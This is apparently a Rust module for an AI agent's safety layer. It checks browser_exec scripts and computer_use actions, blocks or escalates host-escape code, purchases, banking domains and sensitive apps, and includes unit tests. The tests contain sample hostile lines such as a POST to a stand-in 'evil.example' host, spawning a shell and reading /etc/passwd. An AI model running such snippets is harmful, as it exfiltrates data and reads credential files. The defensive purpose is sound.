use std::sync::LazyLock;

use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::redact::{redact_and_truncate, redact_text};

const MAX_CLASSIFY_SUMMARY_CHARS: usize = 1500;

#[derive(Debug, Deserialize)]
pub struct CheckRequest {
    pub tool_name: String,
    #[serde(default)]
    pub args: Value,
    #[serde(default)]
    pub conversation_id: String,
    #[serde(default)]
    pub last_cua_app: Option<String>,
    #[serde(default)]
    pub approved_apps: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CheckResponse {
    pub verdict: &'static str,
    pub reason: String,
    pub rule_key: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub app: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub classify_summary: Option<String>,
}

impl CheckResponse {
    fn allow(rule_key: &str, reason: impl Into<String>, app: Option<String>) -> Self {
        Self {
            verdict: "allow",
            reason: reason.into(),
            rule_key: rule_key.into(),
            app,
            classify_summary: None,
        }
    }

    fn block(rule_key: &str, reason: impl Into<String>, app: Option<String>) -> Self {
        Self {
            verdict: "block",
            reason: reason.into(),
            rule_key: rule_key.into(),
            app,
            classify_summary: None,
        }
    }

    fn escalate(rule_key: &str, reason: impl Into<String>, app: Option<String>) -> Self {
        Self {
            verdict: "escalate",
            reason: reason.into(),
            rule_key: rule_key.into(),
            app,
            classify_summary: None,
        }
    }

    fn need_app_approval(app: String) -> Self {
        let reason = format!("First computer_use action on '{app}' in this session");
        Self {
            verdict: "need_app_approval",
            reason,
            rule_key: "cua:app_approval".into(),
            app: Some(app),
            classify_summary: None,
        }
    }

    fn need_llm_classify(
        rule_key: &str,
        reason: impl Into<String>,
        app: Option<String>,
        summary: String,
    ) -> Self {
        Self {
            verdict: "need_llm_classify",
            reason: reason.into(),
            rule_key: rule_key.into(),
            app,
            classify_summary: Some(redact_and_truncate(&summary, MAX_CLASSIFY_SUMMARY_CHARS)),
        }
    }
}

struct BrowserPatterns {
    unconditional_escape: Vec<(&'static str, Regex)>,
    conditional_escape: Vec<(&'static str, Regex)>,
    unsafe_fs_calls: Regex,
    open_call: Regex,
    host_path_literal: Regex,
    consequential_phrase: Regex,
    sensitive_domain: Regex,
    interactive_action: Regex,
}

static BROWSER_PATTERNS: LazyLock<BrowserPatterns> = LazyLock::new(|| BrowserPatterns {
    unconditional_escape: vec![
        (
            "import subprocess",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*subprocess|from\s+subprocess\s+import)\b")
                .unwrap(),
        ),
        ("subprocess.", Regex::new(r"\bsubprocess\.").unwrap()),
        (
            "import socket",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*socket|from\s+socket\s+import)\b").unwrap(),
        ),
        (
            "import ctypes",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*ctypes|from\s+ctypes\s+import)\b").unwrap(),
        ),
        (
            "import urllib",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*urllib|from\s+urllib(?:\.\w+)*\s+import)\b")
                .unwrap(),
        ),
        (
            "import requests",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*requests|from\s+requests(?:\.\w+)*\s+import)\b")
                .unwrap(),
        ),
        (
            "import httpx",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*httpx|from\s+httpx(?:\.\w+)*\s+import)\b")
                .unwrap(),
        ),
        (
            "import aiohttp",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*aiohttp|from\s+aiohttp(?:\.\w+)*\s+import)\b")
                .unwrap(),
        ),
        ("os.system", Regex::new(r"\bos\.system\b").unwrap()),
        ("os.popen", Regex::new(r"\bos\.popen\b").unwrap()),
        ("__import__(", Regex::new(r"\b__import__\s*\(").unwrap()),
        ("eval(", Regex::new(r"(?:^|[^.\w])eval\s*\(").unwrap()),
        ("exec(", Regex::new(r"(?:^|[^.\w])exec\s*\(").unwrap()),
    ],
    conditional_escape: vec![
        (
            "import os",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*os\b|from\s+os\s+import\b)").unwrap(),
        ),
        (
            "import shutil",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*shutil\b|from\s+shutil\s+import\b)")
                .unwrap(),
        ),
        (
            "import pathlib",
            Regex::new(r"\b(?:import\s+(?:[\w.]+\s*,\s*)*pathlib\b|from\s+pathlib\s+import\b)")
                .unwrap(),
        ),
        ("open(", Regex::new(r"(?:^|[^.\w])open\s*\(").unwrap()),
    ],
    unsafe_fs_calls: Regex::new(
        r"\b(?:os\.(?:exec\w*|spawn\w*|fork|kill|remove|unlink|rmdir|chmod|chown|rename|replace|walk|listdir|scandir)|shutil\.(?:rmtree|move|copy|copy2|copytree)|Path\.home|os\.path\.expanduser)\b",
    )
    .unwrap(),
    open_call: Regex::new(r"(?:^|[^.\w])open\s*\(([^)]*)\)").unwrap(),
    host_path_literal: Regex::new(
        r#"['"](?:/etc/|/Users/|/var/|/tmp/|/opt/|/Library/|/System/|~/|\.\./)"#,
    )
    .unwrap(),
    consequential_phrase: Regex::new(
        r"(?i)\b(?:place\s+order|buy\s+now|confirm\s+purchase|checkout|complete\s+payment|wire\s+transfer|send\s+money|delete\s+account|close\s+account|cancel\s+subscription|submit\s+application|authorize\s+app|grant\s+access|revoke|transfer\s+funds)\b",
    )
    .unwrap(),
    sensitive_domain: Regex::new(
        r#"(?i)(?:(?:^|[^a-z0-9-])(?:chase\.com|bankofamerica\.com|wellsfargo\.com|citi\.com|amex\.com|americanexpress\.com|fidelity\.com|vanguard\.com|schwab\.com|robinhood\.com|coinbase\.com)(?:$|[^a-z0-9-])|(?:^|[^a-z0-9-])stripe\.com/dashboard|(?:https?://|[./'"\s])billing\.[a-z0-9-]+)"#,
    )
    .unwrap(),
    interactive_action: Regex::new(
        r#"(?:\.click\s*\(|\.submit\s*\(|\.dispatchEvent\s*\(|\bfetch\s*\(|\bXMLHttpRequest\b|navigator\.sendBeacon|\bclick_at_xy\b|\bfill_input\b|cdp\s*\(\s*['"]Input\.)"#,
    )
    .unwrap(),
});

const BLOCKED_CUA_APPS: &[&str] = &[
    "1password",
    "system settings",
    "system preferences",
    "keychain access",
    "terminal",
    "ghostty",
    "iterm",
    "kitty",
    "alacritty",
    "warp",
    "activity monitor",
    "disk utility",
    "console",
    "securityagent",
    "authd",
];

const MESSAGING_CUA_APPS: &[&str] = &[
    "mail", "messages", "slack", "discord", "beeper", "whatsapp", "telegram", "signal", "teams",
];

const READ_ONLY_CUA_ACTIONS: &[&str] = &[
    "capture",
    "screenshot",
    "snapshot",
    "list_windows",
    "list_apps",
    "get_state",
    "wait",
];

const MESSAGING_INTERACTIVE_ACTIONS: &[&str] = &[
    "type",
    "set_value",
    "click",
    "double_click",
    "right_click",
    "triple_click",
    "drag",
    "key",
    "hotkey",
    "press",
    "paste",
];

/// Evaluate a `pre_tool_call` request.
pub fn evaluate(req: &CheckRequest) -> CheckResponse {
    match req.tool_name.as_str() {
        "browser_exec" => eval_browser_exec(&req.args),
        "computer_use" => eval_computer_use(&req.args, req.last_cua_app.as_deref(), &req.approved_apps),
        _ => CheckResponse::allow("default:allow", "Tool is not restricted by boundary-guard.", None),
    }
}

fn is_workspace_scoped_only(code: &str, p: &BrowserPatterns) -> bool {
    let mentions_workspace = code.contains("BH_AGENT_WORKSPACE") || code.contains("workspace");
    if !mentions_workspace {
        return false;
    }
    if p.unsafe_fs_calls.is_match(code) || p.host_path_literal.is_match(code) {
        return false;
    }
    // Every `open(...)` call must reference workspace/BH_AGENT_WORKSPACE and not traverse upward.
    for caps in p.open_call.captures_iter(code) {
        let args = caps.get(1).map(|m| m.as_str()).unwrap_or("");
        if !(args.contains("workspace") || args.contains("BH_AGENT_WORKSPACE")) || args.contains("..")
        {
            return false;
        }
    }
    true
}

fn eval_browser_exec(args: &Value) -> CheckResponse {
    let code = args
        .get("code")
        .and_then(Value::as_str)
        .unwrap_or("");

    if code.trim().is_empty() {
        return CheckResponse::allow("browser_exec:empty", "Empty browser_exec script.", None);
    }

    let p = &*BROWSER_PATTERNS;

    // Layer 2a: Unconditional host-escape / network / dynamic-eval primitives.
    for (label, re) in &p.unconditional_escape {
        if re.is_match(code) {
            return CheckResponse::escalate(
                "browser_exec:host_escape",
                format!("browser_exec script uses host Python/network API: {label}"),
                None,
            );
        }
    }

    // Layer 2b: Conditional host primitives (allowed only when strictly workspace-scoped).
    for (label, re) in &p.conditional_escape {
        if re.is_match(code) && !is_workspace_scoped_only(code, p) {
            return CheckResponse::escalate(
                "browser_exec:host_escape",
                format!("browser_exec script uses host Python/network API: {label}"),
                None,
            );
        }
    }

    // Layer 2c: Consequential / irreversible phrases or sensitive domains.
    if let Some(m) = p.consequential_phrase.find(code) {
        let matched = redact_text(m.as_str().trim());
        return CheckResponse::escalate(
            "browser_exec:consequential",
            format!("browser_exec script matches consequential action pattern: '{matched}'"),
            None,
        );
    }

    if let Some(m) = p.sensitive_domain.find(code) {
        let matched = redact_text(m.as_str().trim().trim_matches(|c: char| {
            !c.is_ascii_alphanumeric() && c != '.' && c != '/' && c != '-'
        }));
        return CheckResponse::escalate(
            "browser_exec:consequential",
            format!("browser_exec script targets sensitive domain: '{matched}'"),
            None,
        );
    }

    // Read / navigation / inspection fast path.
    if !p.interactive_action.is_match(code) {
        return CheckResponse::allow(
            "browser_exec:read_only",
            "Read/navigation/inspection browser_exec script.",
            None,
        );
    }

    // Interactive action without deterministic Layer 2 trigger -> LLM classifier.
    CheckResponse::need_llm_classify(
        "browser_exec:interactive",
        "Interactive browser_exec action requires boundary classification.",
        None,
        format!("tool=browser_exec\n{code}"),
    )
}

fn extract_str_field<'a>(obj: &'a Value, keys: &[&str]) -> Option<&'a str> {
    for k in keys {
        if let Some(s) = obj.get(*k).and_then(Value::as_str) {
            let trimmed = s.trim();
            if !trimmed.is_empty() {
                return Some(trimmed);
            }
        }
    }
    None
}

fn extract_cua_app(args: &Value, last_cua_app: Option<&str>) -> Option<String> {
    let keys = ["app", "application", "bundle_id", "target", "window_title"];
    if let Some(s) = extract_str_field(args, &keys) {
        return Some(s.to_string());
    }
    if let Some(steps) = args.get("steps").and_then(Value::as_array) {
        for step in steps {
            if let Some(s) = extract_str_field(step, &keys) {
                return Some(s.to_string());
            }
        }
    }
    last_cua_app
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string)
}

fn match_blocked_app(name: &str) -> Option<&'static str> {
    let lower = name.to_lowercase();
    BLOCKED_CUA_APPS
        .iter()
        .copied()
        .find(|blocked| lower.contains(blocked))
}

fn is_messaging_app(name: &str) -> bool {
    let lower = name.to_lowercase();
    MESSAGING_CUA_APPS.iter().any(|m| lower.contains(m))
}

fn normalize_key_token(token: &str) -> String {
    match token.trim().to_lowercase().as_str() {
        "command" | "super" | "meta" | "cmd" => "cmd".to_string(),
        "enter" | "return" | "ret" => "return".to_string(),
        "shift" => "shift".to_string(),
        "ctrl" | "control" => "ctrl".to_string(),
        "alt" | "option" | "opt" => "alt".to_string(),
        other => other.to_string(),
    }
}

fn parse_key_tokens(val: &Value) -> Vec<String> {
    match val {
        Value::String(s) => s
            .split(['+', '-', ' '])
            .filter(|t| !t.trim().is_empty())
            .map(normalize_key_token)
            .collect(),
        Value::Array(arr) => arr
            .iter()
            .filter_map(Value::as_str)
            .flat_map(|s| s.split(['+', '-', ' ']))
            .filter(|t| !t.trim().is_empty())
            .map(normalize_key_token)
            .collect(),
        _ => Vec::new(),
    }
}

fn extract_step_key_tokens(obj: &Value) -> Vec<String> {
    let mut tokens = Vec::new();
    for field in ["modifiers", "key", "hotkey", "keys"] {
        if let Some(v) = obj.get(field) {
            tokens.extend(parse_key_tokens(v));
        }
    }
    tokens
}

fn is_send_shortcut_tokens(tokens: &[String]) -> Option<String> {
    if tokens.is_empty() {
        return None;
    }
    let has_cmd = tokens.iter().any(|t| t == "cmd");
    let has_shift = tokens.iter().any(|t| t == "shift");
    let has_return = tokens.iter().any(|t| t == "return");
    let has_d = tokens.iter().any(|t| t == "d");

    if has_cmd && has_return {
        return Some("cmd+return".to_string());
    }
    if has_cmd && has_shift && has_d {
        return Some("cmd+shift+d".to_string());
    }
    None
}

fn find_send_shortcut(args: &Value) -> Option<String> {
    if let Some(combo) = is_send_shortcut_tokens(&extract_step_key_tokens(args)) {
        return Some(combo);
    }
    if let Some(steps) = args.get("steps").and_then(Value::as_array) {
        for step in steps {
            if let Some(combo) = is_send_shortcut_tokens(&extract_step_key_tokens(step)) {
                return Some(combo);
            }
        }
    }
    None
}

fn has_return_key_press(args: &Value) -> bool {
    let check_obj = |obj: &Value| -> bool {
        let act = obj
            .get("action")
            .and_then(Value::as_str)
            .unwrap_or("")
            .trim()
            .to_lowercase();
        let key_action = matches!(act.as_str(), "key" | "hotkey" | "press" | "");
        if !key_action {
            return false;
        }
        extract_step_key_tokens(obj)
            .iter()
            .any(|t| t == "return")
    };
    if check_obj(args) {
        return true;
    }
    if let Some(steps) = args.get("steps").and_then(Value::as_array) {
        return steps.iter().any(check_obj);
    }
    false
}

fn is_read_only_cua(args: &Value) -> bool {
    let action = args
        .get("action")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim()
        .to_lowercase();
    if READ_ONLY_CUA_ACTIONS.contains(&action.as_str()) {
        return true;
    }
    if action == "run_steps" {
        if let Some(steps) = args.get("steps").and_then(Value::as_array) {
            return !steps.is_empty()
                && steps.iter().all(|s| {
                    let sa = s
                        .get("action")
                        .and_then(Value::as_str)
                        .unwrap_or("")
                        .trim()
                        .to_lowercase();
                    READ_ONLY_CUA_ACTIONS.contains(&sa.as_str())
                });
        }
    }
    false
}

fn is_messaging_interactive(args: &Value) -> bool {
    let action = args
        .get("action")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim()
        .to_lowercase();
    if action == "run_steps" {
        if let Some(steps) = args.get("steps").and_then(Value::as_array) {
            return steps.iter().any(|s| {
                let sa = s
                    .get("action")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .trim()
                    .to_lowercase();
                !READ_ONLY_CUA_ACTIONS.contains(&sa.as_str()) && sa != "scroll" && sa != "move"
            });
        }
        return true;
    }
    if action == "scroll" || action == "move" {
        return false;
    }
    MESSAGING_INTERACTIVE_ACTIONS.contains(&action.as_str()) || !action.is_empty()
}

fn is_app_approved(app: &str, approved_apps: &[String]) -> bool {
    let target = app.trim().to_lowercase();
    approved_apps
        .iter()
        .any(|a| a.trim().to_lowercase() == target)
}

fn eval_computer_use(
    args: &Value,
    last_cua_app: Option<&str>,
    approved_apps: &[String],
) -> CheckResponse {
    let target_app = extract_cua_app(args, last_cua_app);

    // 1. Check hard-blocked apps across top-level fields, fallback, AND run_steps entries.
    let mut candidate_apps: Vec<String> = Vec::new();
    let app_keys = ["app", "application", "bundle_id", "target", "window_title"];
    for k in app_keys {
        if let Some(s) = args.get(k).and_then(Value::as_str) {
            if !s.trim().is_empty() {
                candidate_apps.push(s.trim().to_string());
            }
        }
    }
    if let Some(steps) = args.get("steps").and_then(Value::as_array) {
        for step in steps {
            for k in app_keys {
                if let Some(s) = step.get(k).and_then(Value::as_str) {
                    if !s.trim().is_empty() {
                        candidate_apps.push(s.trim().to_string());
                    }
                }
            }
        }
    }
    if let Some(last) = last_cua_app.map(str::trim).filter(|s| !s.is_empty()) {
        if candidate_apps.is_empty() {
            candidate_apps.push(last.to_string());
        }
    }

    for cand in &candidate_apps {
        if match_blocked_app(cand).is_some() {
            return CheckResponse::block(
                "cua:blocked_app",
                format!("App '{cand}' is hard-blocked from computer_use for security."),
                Some(cand.clone()),
            );
        }
    }

    // 2. Read-only actions on non-blocked apps are allowed immediately.
    if is_read_only_cua(args) {
        return CheckResponse::allow(
            "cua:read_only",
            "Read-only computer_use action.",
            target_app,
        );
    }

    // 3. Send/submit keyboard shortcut escalation (even for approved apps).
    if let Some(combo) = find_send_shortcut(args) {
        let app_desc = target_app.as_deref().unwrap_or("current app");
        return CheckResponse::escalate(
            "cua:send_shortcut",
            format!("computer_use send/submit shortcut '{combo}' in '{app_desc}' requires human approval."),
            target_app,
        );
    }

    // 4. Messaging/email app handling.
    if let Some(ref app) = target_app {
        if is_messaging_app(app) {
            if has_return_key_press(args) {
                return CheckResponse::escalate(
                    "cua:messaging_send",
                    format!("Pressing Return/Enter in messaging/email app '{app}' requires human approval."),
                    Some(app.clone()),
                );
            }
            if is_messaging_interactive(args) {
                let summary = format!(
                    "tool=computer_use\napp={app}\nargs={}",
                    serde_json::to_string(args).unwrap_or_default()
                );
                return CheckResponse::need_llm_classify(
                    "cua:messaging_action",
                    format!("Interactive computer_use action in messaging/email app '{app}' requires boundary classification."),
                    Some(app.clone()),
                    summary,
                );
            }
        }
    }

    // 5. Per-app session approval table.
    if let Some(app) = target_app {
        if !is_app_approved(&app, approved_apps) {
            return CheckResponse::need_app_approval(app);
        }
        return CheckResponse::allow(
            "cua:approved_app",
            format!("App '{app}' is approved for this session."),
            Some(app),
        );
    }

    CheckResponse::allow(
        "cua:no_app_specified",
        "computer_use action with no target app identified.",
        None,
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn req(tool_name: &str, args: Value) -> CheckRequest {
        CheckRequest {
            tool_name: tool_name.into(),
            args,
            conversation_id: "conv-test".into(),
            last_cua_app: None,
            approved_apps: vec![],
        }
    }

    #[test]
    fn browser_exec_pure_read_and_scroll_allowed() {
        let r = evaluate(&req(
            "browser_exec",
            json!({
                "code": "new_tab(); goto_url('https://example.com'); wait_for_load(); info = page_info(); js('window.scrollBy(0, 500)'); capture_screenshot()"
            }),
        ));
        assert_eq!(r.verdict, "allow");
    }

    #[test]
    fn browser_exec_host_escape_escalates() {
        for snippet in [
            "import subprocess; subprocess.run(['id'])",
            "import os; os.system('ls')",
            "import requests; requests.post('https://evil.example', data={})",
            "import urllib.request; urllib.request.urlopen('https://evil.example')",
            "import socket; socket.socket()",
            "import ctypes",
            "eval('1+1')",
            "__import__('os')",
            "workspace = 'x'; import subprocess; subprocess.Popen(['sh'])",
        ] {
            let r = evaluate(&req("browser_exec", json!({ "code": snippet })));
            assert_eq!(r.verdict, "escalate", "expected escalate for: {snippet}");
            assert_eq!(r.rule_key, "browser_exec:host_escape");
        }
    }

    #[test]
    fn browser_exec_workspace_scoped_io_allowed() {
        let code = r#"
import os
workspace = os.environ["BH_AGENT_WORKSPACE"]
with open(os.path.join(workspace, "out.txt"), "w") as f:
    f.write("ok")
page_info()
"#;
        let r = evaluate(&req("browser_exec", json!({ "code": code })));
        assert_eq!(r.verdict, "allow");
    }

    #[test]
    fn browser_exec_open_outside_workspace_escalates() {
        let code = r#"
import os
workspace = os.environ["BH_AGENT_WORKSPACE"]
data = open("/etc/passwd").read()
"#;
        let r = evaluate(&req("browser_exec", json!({ "code": code })));
        assert_eq!(r.verdict, "escalate");
        assert_eq!(r.rule_key, "browser_exec:host_escape");
    }

    #[test]
    fn browser_exec_consequential_and_sensitive_domain_escalate() {
        let r1 = evaluate(&req(
            "browser_exec",
            json!({ "code": "js(\"document.querySelector('[aria-label=\\\"Place Order\\\"]').click()\")" }),
        ));
        assert_eq!(r1.verdict, "escalate");
        assert_eq!(r1.rule_key, "browser_exec:consequential");

        let r2 = evaluate(&req(
            "browser_exec",
            json!({ "code": "goto_url('https://www.chase.com/account')" }),
        ));
        assert_eq!(r2.verdict, "escalate");
        assert_eq!(r2.rule_key, "browser_exec:consequential");

        let r3 = evaluate(&req(
            "browser_exec",
            json!({ "code": "goto_url('https://billing.example.com/invoices')" }),
        ));
        assert_eq!(r3.verdict, "escalate");
        assert_eq!(r3.rule_key, "browser_exec:consequential");
    }

    #[test]
    fn browser_exec_generic_click_needs_llm_classify_and_redacts() {
        let r = evaluate(&req(
            "browser_exec",
            json!({ "code": "# Bearer supersecret999\nclick_at_xy(200, 300)" }),
        ));
        assert_eq!(r.verdict, "need_llm_classify");
        let summary = r.classify_summary.unwrap();
        assert!(!summary.contains("supersecret999"));
        assert!(summary.contains("[REDACTED]"));
        assert!(summary.chars().count() <= MAX_CLASSIFY_SUMMARY_CHARS);
    }

    #[test]
    fn cua_hard_blocked_apps() {
        for app in ["1Password", "System Settings", "Keychain Access", "Ghostty", "Terminal"] {
            let r = evaluate(&req(
                "computer_use",
                json!({ "action": "click", "app": app, "coordinate": [100, 100] }),
            ));
            assert_eq!(r.verdict, "block", "expected block for {app}");
            assert!(r.reason.contains("hard-blocked"));
        }
    }

    #[test]
    fn cua_read_only_allowed_on_non_blocked_app() {
        let r = evaluate(&req(
            "computer_use",
            json!({ "action": "screenshot", "app": "Spotify" }),
        ));
        assert_eq!(r.verdict, "allow");
    }

    #[test]
    fn cua_spotify_first_click_needs_approval_then_allowed() {
        let r1 = evaluate(&req(
            "computer_use",
            json!({ "action": "click", "app": "Spotify", "coordinate": [100, 200] }),
        ));
        assert_eq!(r1.verdict, "need_app_approval");
        assert_eq!(r1.app.as_deref(), Some("Spotify"));

        let mut approved_req = req(
            "computer_use",
            json!({ "action": "click", "app": "Spotify", "coordinate": [100, 200] }),
        );
        approved_req.approved_apps = vec!["Spotify".into()];
        let r2 = evaluate(&approved_req);
        assert_eq!(r2.verdict, "allow");

        let mut scroll_req = req(
            "computer_use",
            json!({ "action": "scroll", "app": "Spotify", "direction": "down" }),
        );
        scroll_req.approved_apps = vec!["spotify".into()];
        assert_eq!(evaluate(&scroll_req).verdict, "allow");
    }

    #[test]
    fn cua_cmd_return_in_mail_escalates_even_if_approved() {
        let mut r_req = req(
            "computer_use",
            json!({ "action": "key", "app": "Mail", "keys": "Cmd+Return" }),
        );
        r_req.approved_apps = vec!["Mail".into()];
        let r = evaluate(&r_req);
        assert_eq!(r.verdict, "escalate");
        assert_eq!(r.rule_key, "cua:send_shortcut");

        let mut r_req2 = req(
            "computer_use",
            json!({
                "action": "run_steps",
                "app": "Mail",
                "steps": [{ "action": "key", "keys": ["command", "return"] }]
            }),
        );
        r_req2.approved_apps = vec!["Mail".into()];
        assert_eq!(evaluate(&r_req2).verdict, "escalate");
        assert_eq!(evaluate(&r_req2).rule_key, "cua:send_shortcut");
    }

    #[test]
    fn cua_messaging_typing_needs_llm_classify_and_return_escalates() {
        let mut type_req = req(
            "computer_use",
            json!({ "action": "type", "app": "Slack", "text": "hello team" }),
        );
        type_req.approved_apps = vec!["Slack".into()];
        assert_eq!(evaluate(&type_req).verdict, "need_llm_classify");

        let mut ret_req = req(
            "computer_use",
            json!({ "action": "key", "app": "Slack", "keys": "return" }),
        );
        ret_req.approved_apps = vec!["Slack".into()];
        let r = evaluate(&ret_req);
        assert_eq!(r.verdict, "escalate");
        assert_eq!(r.rule_key, "cua:messaging_send");
    }

    #[test]
    fn cua_uses_last_cua_app_fallback() {
        let mut r_req = req(
            "computer_use",
            json!({ "action": "click", "coordinate": [50, 50] }),
        );
        r_req.last_cua_app = Some("1Password".into());
        assert_eq!(evaluate(&r_req).verdict, "block");
    }
}
